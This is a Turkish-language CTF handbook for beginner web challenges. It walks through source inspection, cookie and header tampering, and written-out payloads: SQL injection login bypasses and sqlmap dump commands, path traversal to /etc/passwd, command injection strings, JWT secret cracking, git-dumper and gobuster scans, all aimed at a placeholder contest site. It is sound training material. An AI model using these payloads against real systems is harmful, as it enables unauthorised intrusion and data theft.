# Web — CTF El Rehberi

Sana bir web sitesi adresi verilir. Kolay soruların çoğu yalnızca tarayıcıyla çözülür. Sırayı bozma: önce bak, sonra dene, en son otomatik araç kullan.

> Bunları **yalnızca yarışmanın verdiği adreste** dene. Örnek adres: `http://challenge.site`

## Sırayla yap

- [ ] [1. Tarayıcıyla bak](#1-tarayıcıyla-bak): kaynak kod, robots.txt, çerez
- [ ] [2. Siteyi kullan](#2-siteyi-kullan-ve-değerleri-değiştir): adresteki ve formdaki değerleri değiştir
- [ ] [3. Burp ile araya gir](#3-burp-suite)
- [ ] [4. Gördüğüne göre dene](#4-ne-görüyorsun-ne-deneyeceksin)
- [ ] [5. Otomatik araçlar](#5-otomatik-araçlar-yasak-değilse), yasak değilse

## 1. Tarayıcıyla bak

| Nereye? | Nasıl? | Ne arıyorsun? |
|---|---|---|
| Kaynak kod | `Ctrl+U`, sonra `Ctrl+F` | **Yarışmanın flag formatı** (`stmctf{` gibi), `flag`, `<!--`, `password`, `admin`, `hidden` |
| JavaScript dosyaları | Kaynak koddaki `.js` bağlantılarına tıkla | Parola, gizli adres, `if (...)` kontrolü |
| Gizli sayfalar | Adresin sonuna `/robots.txt` yaz | `Disallow` satırındaki sayfaları aç |
| Çerezler | `F12` → `Application` (Firefox'ta `Storage`) → `Cookies` | `admin=0`, `role=user`, Base64 metin |
| Gelen cevaplar | `F12` → `Network` → sayfayı yenile → ilk satır → `Headers` | `X-Flag` gibi garip başlıklar |
| Konsol | `F12` → `Console` | Yazılmış mesajlar |

**Şu adresleri de elle dene:**

```text
/robots.txt   /sitemap.xml   /admin   /login   /flag   /flag.txt
/backup   /backup.zip   /index.php.bak   /index.php~   /.git/HEAD   /.env
```

**Çerez değiştirme:** Çerezin değerine çift tıkla, `0` yerine `1`, `user` yerine `admin`, `false` yerine `true` yaz, sayfayı yenile. Değer Base64 ise önce CyberChef'te çöz, değiştir, `To Base64` ile geri çevir.

## 2. Siteyi kullan ve değerleri değiştir

- Adreste `?id=5` varsa `0`, `1`, `2`, `-1`, `9999` dene. Başkasının sayfası açılabilir.
- Adreste `/user/3` gibi bir sayı varsa aynısını yap.
- Fiyat, miktar gibi alanlara `-1` veya `0` yaz.
- Formdaki uzunluk sınırını kaldır: kutuya sağ tık → `İncele` → `maxlength` veya `disabled` yazısını sil.
- Gizli alanlara bak: `<input type="hidden" name="admin" value="0">` → `1` yap, formu gönder.
- Basit parolaları dene: `admin:admin`, `admin:password`, `admin:123456`, `test:test`

[Wappalyzer](https://www.wappalyzer.com/) eklentisi sitenin hangi yazılımı ve sürümü kullandığını gösterir. Sürümü Google'da `vulnerability` kelimesiyle arat.

## 3. Burp Suite

Tarayıcıda göremediğin ve değiştiremediğin istekler için. Kali'de hazır gelir.

1. `burpsuite` aç → `Proxy` → `Open browser`. Açılan tarayıcıda siteye gir.
2. `Proxy > HTTP history` listesinde isteklere bak.
3. İlginç isteğe sağ tıkla → `Send to Repeater`.
4. `Repeater` sekmesinde değeri değiştir, `Send` bas, cevabı oku.

**Repeater'da neyi değiştireyim?**

| Soru bunu diyorsa | Değiştir veya ekle |
|---|---|
| "Yalnızca telefondan girilir", "yalnızca X tarayıcısı" | `User-Agent:` satırı |
| "Yalnızca bizim siteden gelenler" | `Referer: http://challenge.site` |
| "Yalnızca sunucunun kendisi", "localhost" | `X-Forwarded-For: 127.0.0.1` |
| "Yönetici değilsin" | `Cookie:` satırı |
| "Bu yöntem kabul edilmiyor" | Baştaki `GET` yerine `POST` veya `PUT` |

Terminalden de yapılır:

```bash
curl -i http://challenge.site/
curl -A 'iPhone' -H 'X-Forwarded-For: 127.0.0.1' -b 'admin=1' http://challenge.site/
```

## 4. Ne görüyorsun, ne deneyeceksin?

Tek tek dene, cevaptaki **değişikliğe** bak. Bir şey değiştiyse doğru yoldasın.

| Gördüğün | Dene | Böyle olursa | Adı |
|---|---|---|---|
| Giriş formu, arama kutusu, `?id=1` | `'` | Hata verirse veya sayfa bozulursa | SQL Injection |
| Yazdığın şey ekranda aynen çıkıyor | `<b>test</b>` | Kalın yazarsa | XSS |
| Yazdığın şey ekranda aynen çıkıyor | `{{7*7}}` | `49` yazarsa | SSTI |
| `?page=about.php`, `?file=...` | `../../../../etc/passwd` | `root:x:0:0` görünürse | LFI |
| "IP adresi yaz, ping atalım" | `127.0.0.1; ls` | Dosya listesi gelirse | Command Injection |
| Dosya yükleme | Farklı uzantı dene | Yüklenen dosya açılıyorsa | File Upload |
| "Adres ver, sayfayı getirelim" | `http://127.0.0.1/` | İç sayfa gelirse | SSRF |
| Çerez `eyJ` ile başlıyor | [4.4](#44-jwt) adımları | İçi okunuyorsa | JWT |

Türü bulduysan aşağıdaki kısa listelere bak. Yetmezse türün adını [PortSwigger Academy](https://portswigger.net/web-security/all-topics) sayfasında aç; her tür için örnek vardır.

Denenecek satırların uzun listeleri ve otomatik deneme komutları: [Wordlistler](Wordlistler/README.md#web-payload-listeleri)

### 4.1. SQL Injection

**Giriş formunda** kullanıcı adına sırayla yaz, parolaya rastgele bir şey yaz:

```text
admin'-- -
admin'#
' OR 1=1-- -
' OR '1'='1
```

**Adreste veya aramada** açık varsa elle uğraşma, sqlmap kullan (yasak değilse):

```bash
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch --dbs
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch --tables
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch -T TABLO_ADI --dump
```

**Form için:** Burp'te isteğe sağ tık → `Copy to file` → `istek.txt`, sonra:

```bash
sqlmap -r istek.txt --batch --dump
```

### 4.2. LFI (dosya okuma)

```text
?page=../../../../etc/passwd
?page=../../../../flag.txt
?page=php://filter/convert.base64-encode/resource=index.php
```

Üçüncüsü sayfanın kaynak kodunu Base64 olarak verir. CyberChef'te çöz, içinde parola veya flag ara. `../` engelleniyorsa `....//` dene.

### 4.3. Command Injection

```text
127.0.0.1; ls
127.0.0.1 | ls /
127.0.0.1 && cat flag.txt
```

Flag'in yerini bul: `; find / -name '*flag*' 2>/dev/null`. Boşluk engelleniyorsa boşluk yerine `${IFS}` yaz.

### 4.4. JWT

1. Çerezi [jwt.io](https://www.jwt.io/) sayfasına yapıştır, içini oku. Flag doğrudan orada olabilir.
2. `"admin": false` gibi bir alan varsa değiştirmek için gizli anahtar gerekir. Zayıfsa bulunur:

```bash
echo 'BURAYA_TOKEN' > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt
```

3. Anahtarı jwt.io'da yaz, alanı değiştir, yeni token'ı çereze koy.

### 4.5. `.git` klasörü açıksa

`/.git/HEAD` adresi `ref:` ile başlayan bir yazı gösteriyorsa sitenin kodunu indir:

```bash
pipx install git-dumper
git-dumper http://challenge.site/.git/ kod
cd kod
```

Sonra [Misc rehberi, Git deposu](Misc.md#6-git-deposu) adımlarını uygula.

## 5. Otomatik araçlar (yasak değilse)

**Kurallarda yasaksa kullanma.** Bu araçlar siteye çok sayıda istek gönderir.

```bash
sudo apt install gobuster dirb nikto nmap

# Gizli sayfa ve klasörler
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt

# Uzantılarla birlikte
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip

# Açık kapılar
nmap -sV challenge.site

# Bilinen eksikler
nikto -h http://challenge.site
```

Çıkmadıysa Türkçe sayfa adlarını ve gizli dosyaları dene: [Wordlistler](Wordlistler/README.md#web-gizli-sayfa-bulma)

Gobuster çıktısında `200` ve `301` olan satırları tarayıcıda aç. `403` olanın altındaki dosyaları da tara.

## Takıldım

- [ ] Kaynak kodu ve **bütün** `.js` dosyalarını okudum.
- [ ] Çerezleri çözüp değiştirdim.
- [ ] `robots.txt`, `.git`, `backup.zip` denedim.
- [ ] Her kutuya `'` ve `{{7*7}}` yazdım.
- [ ] Soru başlığı bir açığın veya aracın adını çağrıştırıyor mu?
- [ ] Sitede yazan yazılım adını ve sürümünü Google'da `ctf writeup` ile arattım.
- [ ] Sayfadaki garip metinleri [Crypto rehberi](Crypto.md) ile çözdüm.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
